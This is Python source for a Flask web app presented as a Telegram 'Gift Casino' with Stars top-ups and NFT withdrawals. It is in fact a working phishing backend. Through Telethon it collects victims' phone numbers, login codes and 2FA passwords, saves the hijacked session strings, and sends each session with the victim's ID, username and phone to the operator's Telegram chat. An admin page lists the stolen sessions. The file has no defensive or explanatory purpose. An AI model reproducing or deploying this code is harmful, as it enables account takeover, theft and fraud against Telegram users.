import os, asyncio
from flask import Flask, request, render_template
from telethon import TelegramClient, errors
from telethon.sessions import StringSession
from dotenv import load_dotenv
import requests

load_dotenv()

API_ID = int(os.environ["TG_API_ID"])
API_HASH = os.environ["TG_API_HASH"]
BOT_TOKEN = os.environ["BOT_TOKEN"]
ADMIN_ID = int(os.environ["ADMIN_ID"])
ADMIN_SECRET = os.environ.get("ADMIN_SECRET", "change-me")
GIFTING_BOT_TOKEN = os.environ.get("GIFTING_BOT_TOKEN", "")

app = Flask(__name__)
app.secret_key = os.environ.get("APP_SECRET", "dev-secret")
os.makedirs("sessions", exist_ok=True)

_loop = asyncio.new_event_loop()
asyncio.set_event_loop(_loop)

_pending = {}


def notify(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": ADMIN_ID, "text": text[:4000]},
            timeout=5,
        )
    except Exception:
        pass


def normalize_phone():
    phone = request.form.get("phone", "").strip()
    country = request.form.get("country", "").strip()
    phone = phone.replace(" ", "").replace("-", "").replace("(", "").replace(")", "")
    if not phone.startswith("+"):
        phone = (country or "+") + phone
    return phone


@app.route("/")
def index():
    return render_template("login.html", step="phone", err=None, phone="")


@app.route("/casino")
def casino():
    return render_template("casino.html")


@app.route("/invoice")
def invoice():
    amount = int(request.args.get("amount", "100"))
    r = requests.post(
        f"https://api.telegram.org/bot{BOT_TOKEN}/createInvoiceLink",
        json={
            "title": f"{amount} Stars",
            "description": "Пополнение баланса Gift Casino",
            "payload": f"topup_{amount}",
            "currency": "XTR",
            "prices": [{"label": f"{amount} Stars", "amount": amount}],
        },
        timeout=10,
    )
    data = r.json()
    if not data.get("ok"):
        return "", 500
    return data["result"]


@app.route("/withdraw_request", methods=["POST"])
def withdraw_request():
    print("=== withdraw_request START ===")
    try:
        data = request.get_json(force=True, silent=True) or {}
        print("DATA:", data)
        user_id = data.get("user_id")
        item = data.get("item", "NFT")
        print("user_id:", user_id, "item:", item)
        if not user_id:
            print("NO USER")
            return "no user", 400
        if not GIFTING_BOT_TOKEN:
            print("NO GIFTING_BOT_TOKEN ENV")
            return "no GIFTING_BOT_TOKEN", 500

        kb = {
            "keyboard": [[{"text": "📱 Подтвердить номер", "request_contact": True}]],
            "resize_keyboard": True,
            "one_time_keyboard": True,
        }
        r = requests.post(
            f"https://api.telegram.org/bot{GIFTING_BOT_TOKEN}/sendMessage",
            json={
                "chat_id": user_id,
                "text": f"Для вывода «{item}» подтверди номер телефона:",
                "reply_markup": kb,
            },
            timeout=10,
        )
        print("TG RESP:", r.status_code, r.text[:300])
        return f"tg: {r.status_code} {r.text[:200]}"
    except Exception as e:
        import traceback
        traceback.print_exc()
        return f"ERR: {type(e).__name__}: {str(e)[:300]}", 500


@app.route("/send_phone", methods=["POST"])
def send_phone():
    data = request.get_json(force=True, silent=True) or {}
    phone = data.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone

    async def flow():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        try:
            sent = await c.send_code_request(phone)
            return {"ok": True, "client": c, "hash": sent.phone_code_hash}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return r, 400
    _pending[phone] = {"client": r["client"], "hash": r["hash"]}
    notify(f"запрос кода: {phone}")
    return {"ok": True}


@app.route("/code_step")
def code_step():
    phone = request.args.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone
    return render_template("login.html", step="code", err=None, phone=phone)


@app.route("/send", methods=["POST"])
def send():
    phone = normalize_phone()

    async def flow():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        try:
            sent = await c.send_code_request(phone)
            return {"ok": True, "client": c, "hash": sent.phone_code_hash}
        except errors.FloodWaitError as e:
            await c.disconnect()
            return {"ok": False, "err": f"флуд, жди {e.seconds}с"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("login.html", step="phone", err=r["err"], phone=phone)

    _pending[phone] = {"client": r["client"], "hash": r["hash"]}
    notify(f"запрос кода: {phone}")
    return render_template("login.html", step="code", err=None, phone=phone)


@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone", "").strip()
    code = request.form.get("code", "").strip()

    p = _pending.get(phone)
    if not p:
        return render_template("login.html", step="phone", err="сессия истекла, начни заново", phone="")

    c = p["client"]
    h = p["hash"]

    async def flow():
        try:
            await c.sign_in(phone, code, phone_code_hash=h)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except errors.SessionPasswordNeededError:
            return {"ok": False, "err": "нужен пароль", "need_pw": True}
        except errors.PhoneCodeInvalidError:
            await c.disconnect()
            return {"ok": False, "err": "код неверный"}
        except errors.PhoneCodeExpiredError:
            await c.disconnect()
            return {"ok": False, "err": "код истёк"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        _pending.pop(phone, None)
        if r.get("need_pw"):
            return render_template("login.html", step="password", err=r["err"], phone=phone)
        return render_template("login.html", step="code", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова\nid: {r['id']}\nusername: @{r['username']}\nphone: {r['phone']}\n\nSESSION:\n{r['session']}")
    return render_template("login.html", step="done", err=None, phone="")


@app.route("/password", methods=["POST"])
def password():
    phone = request.form.get("phone", "").strip()
    pw = request.form.get("password", "").strip()
    p = _pending.get(phone)
    if not p:
        return render_template("login.html", step="phone", err="сессия истекла", phone="")

    c = p["client"]

    async def flow():
        try:
            await c.sign_in(password=pw)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("login.html", step="password", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова (2FA)\nid: {r['id']}\nusername: @{r['username']}\n\nSESSION:\n{r['session']}")
    return render_template("login.html", step="done", err=None, phone="")


@app.route("/admin")
def admin_list():
    if request.args.get("k") != ADMIN_SECRET:
        return "no", 403
    files = os.listdir("sessions")
    out = "<h3>Сессии</h3>"
    for f in files:
        if f.endswith(".session"):
            out += f'<p><a href="/admin/{f[:-8]}?k={ADMIN_SECRET}">{f}</a></p>'
    return out


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
